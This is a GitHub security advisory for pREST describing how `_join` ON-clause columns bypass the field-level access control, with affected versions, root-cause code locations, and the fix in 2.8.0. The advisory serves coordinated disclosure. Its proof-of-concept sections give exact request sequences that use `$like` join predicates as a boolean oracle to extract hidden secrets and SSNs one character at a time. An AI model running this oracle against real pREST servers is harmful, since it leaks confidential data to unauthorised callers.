---
title: '_join ON clause bypasses the field ACL: hidden columns readable via a boolean oracle (incomplete fix of GHSA-48r9-g6f9-x3gm)'
summary: Join on a column you're not allowed to read, and whether any rows come back gives its value away one character at a time. By default pREST doesn't ask for a login first.
ghsa: GHSA-r67c-j9x6-j893
repo: prest/prest
severity: high
cvss: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N
score: 7.5
cwes: [CWE-863]
ecosystem: go
packages:
  - { name: github.com/prest/prest/v2, affected: '<= 2.7.0', patched: '>= 2.8.0' }
fixes:
  - https://github.com/prest/prest/commit/c3188d8433460dbfc703d23bb3b7836cac2e9684
credits:
  - { login: johnny-y-wang, role: reporter }
  - { login: arxdsilva, role: remediation_developer }
  - { login: NotAFlightRisk, role: reporter }
  - { login: arxdsilva, role: coordinator }
timeline:
  - { date: 2026-11-11, event: reported, note: by us as GHSA-g3rj-23r5-845r }
  - { date: 2026-12-13, event: patched }
  - { date: 2026-12-19, event: released, note: 2.8.0 }
  - { date: 2026-12-19, event: published }
links:
  - { label: The advisory this one follows on from, url: 'https://github.com/prest/prest/security/advisories/GHSA-48r9-g6f9-x3gm' }
---

## Summary

The field ACL (`[access] restrict = true` plus `[[access.tables]]`) is not applied to the two column operands of a `_join` `ON` clause. GHSA-48r9-g6f9-x3gm (2.5.3) added `unreadableColumn` for WHERE, `_or`, `_count`, `_groupby` and `_order` columns, but `reqcols.Extract` skips `_join`. A caller can therefore compare a column it may not read, either in a table with no read permission or in a field left out of `fields`, against a column it controls, using `$like`, `$gt` or `$lt`. Whether rows come back acts as a true/false oracle that recovers the hidden value character by character. This is the same oracle the GHSA-48r9 fix closed for WHERE filters, moved into `ON`.

Affected: `github.com/prest/prest/v2` <= 2.6.0 and `main` (376222a). Both the Postgres and MySQL adapters use `reqcols.Extract`.

## Details

- `internal/reqcols/reqcols.go` `Extract` (v2.6.0 lines 23-58) never reads `_join`. Its test lists `_join` under "reserved params ignored".
- `adapters/postgres/postgres.go:1036` `joinClauseSQL` emits `JOIN "t" ON "a"."b" <op> "c"."d"` with both operands from the request.
- `controllers/read_fields.go:22` `unreadableColumn` only sees the columns `Extract` returns. `FieldsPermissions` and `joinedFields` keep the hidden columns out of the projection, but the `ON` predicate is still evaluated.

## Proof of concept

Official image `prest/prest:v2.6.0`, PostgreSQL 16, no auth (the anonymous ACL). With `auth.enabled`, any token holder is in the same position.

```sql
CREATE TABLE comments (id serial PRIMARY KEY, body text);
CREATE TABLE employees (id serial PRIMARY KEY, name text, ssn text);
CREATE TABLE api_keys (id serial PRIMARY KEY, owner text, secret text);
INSERT INTO employees (name, ssn) VALUES ('alice','123-45-6789');
INSERT INTO api_keys (owner, secret) VALUES ('ops','sk_live_Q7xP2mN9vR4tZ8');
```

```toml
[access]
restrict = true
[[access.tables]]
name = "comments"
permissions = ["read", "write"]
fields = ["id", "body"]
[[access.tables]]
name = "employees"
permissions = ["read"]
fields = ["id", "name"]
```

Controls (correctly denied):

- `GET /app/public/api_keys` returns 401.
- `GET /app/public/employees?ssn=123-45-6789` returns 403 `column "ssn" is not readable on this table`.
- `GET /app/public/comments?_join=inner:api_keys:api_keys.id:$eq:comments.id&api_keys.secret=x` returns 403.

Oracle:

1. `POST /app/public/comments {"body":"x"}` returns row id N.
2. `PATCH /app/public/comments?id=N {"body":"sk_%"}`
3. `GET /app/public/comments?comments.id=N&_join=inner:api_keys:api_keys.secret:$like:comments.body` returns 200 `[{"id":N,"body":"sk_%"}]`. With `zz%` it returns `[]`.
4. Repeat steps 2-3 one character at a time. This recovered `sk_live_Q7xP2mN9vR4tZ8`. The same loop on `GET /app/public/employees?name=alice&comments.id=N&_join=inner:comments:employees.ssn:$like:comments.body` recovered `123-45-6789` from the field that `fields` hides.

Reproduced on v2.6.0 and on `main` (376222a).

## Impact

Anyone allowed to read one table and write a text column in any permitted table can read every value of every column the database role can `SELECT`. That includes tables with no read permission and fields excluded by `fields`. The pREST control-plane tables are still blocked by `ReservedTable`. Integrity and availability are not affected.

CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N (7.5), the same as GHSA-48r9 under the anonymous ACL.

## Suggested fix

Add both `ON` operands to `reqcols.Extract`, so the existing `unreadableColumn` check covers them for every adapter. We have a tested patch: the oracle returns 403, joins on readable columns still work, and unit tests pass. It is available on request. Note that it makes a join whose `ON` names an unreadable column return 403, so the "joinable but never readable" case in `TestJoinRestricted_DoesNotLeakUnreadableJoinedTable` changes. The alternative is to allow only `$eq` in `ON` for unreadable columns, which still leaves a guess-confirm oracle.

Reported by Hinoki Security.

## Our report

When field-level access control is on (`access.restrict`), `_join` lets a caller reference a column they are denied. `joinClauseSQL` builds the `ON` predicate from the client's `col1`/`col2` with only an identifier check, and `reqcols.Extract` - the gate that feeds `unreadableColumn` - collects columns from filters, `_or`, `_count`, `_groupby` and `_order` but not from `_join`. So a denied column placed in a join `ON` clause is never checked, and row presence leaks its value. This is the join position the fix for GHSA-48r9-g6f9-x3gm did not cover.

`RequestColumns` (`adapters/postgres/request_columns.go:15`) adds only the join target table, not the ON-clause columns. `joinClauseSQL` (`adapters/postgres/postgres.go:1002`) validates `col1`/`col2` with `ident.IsValid` and a two-part split, which is SQL-safety only. `unreadableColumn` (`controllers/read_fields.go:22`) iterates only the columns Extract returned, so it never sees the ON operands. The operator is attacker-chosen through `GetQueryOperator` (`$eq`, `$gt`, `$like` and the rest).

A caller with table access but a denied column can read that column's values through `_join` ON predicates, one match per request, bypassing the field-level access control. Extraction needs a join-partner table to compare against, so it is an oracle rather than direct disclosure.

## Our proof of concept

With `access.restrict` on and a role allowed the `employees` table but denied its `ssn` column:

```
GET /app/public/employees?_select=id&_join=inner:partner:employees.ssn:$like:partner.guess&id=$eq.42
```

builds `... INNER JOIN "partner" ON "employees"."ssn" LIKE "partner"."guess" WHERE "employees"."id" = $1`. Row 42 comes back only if `employees.ssn` matches a value in `partner.guess`. A filter on the same column (`?ssn=$eq.x`) is rejected; only the join position is missed. With a controllable or enumerable partner table and `$like`/`$eq`, this is a per-request boolean oracle over the denied column.

## Patches

Fixed in 2.8.0, for Postgres, MySQL and TimescaleDB. Both sides of an `ON` clause go through the same check as filters now, so a join that names a column you can't read gets a 403. That includes a plain `$eq`, as it'd still confirm a guess. 2.7.0 came out before the fix, so it's affected as well.
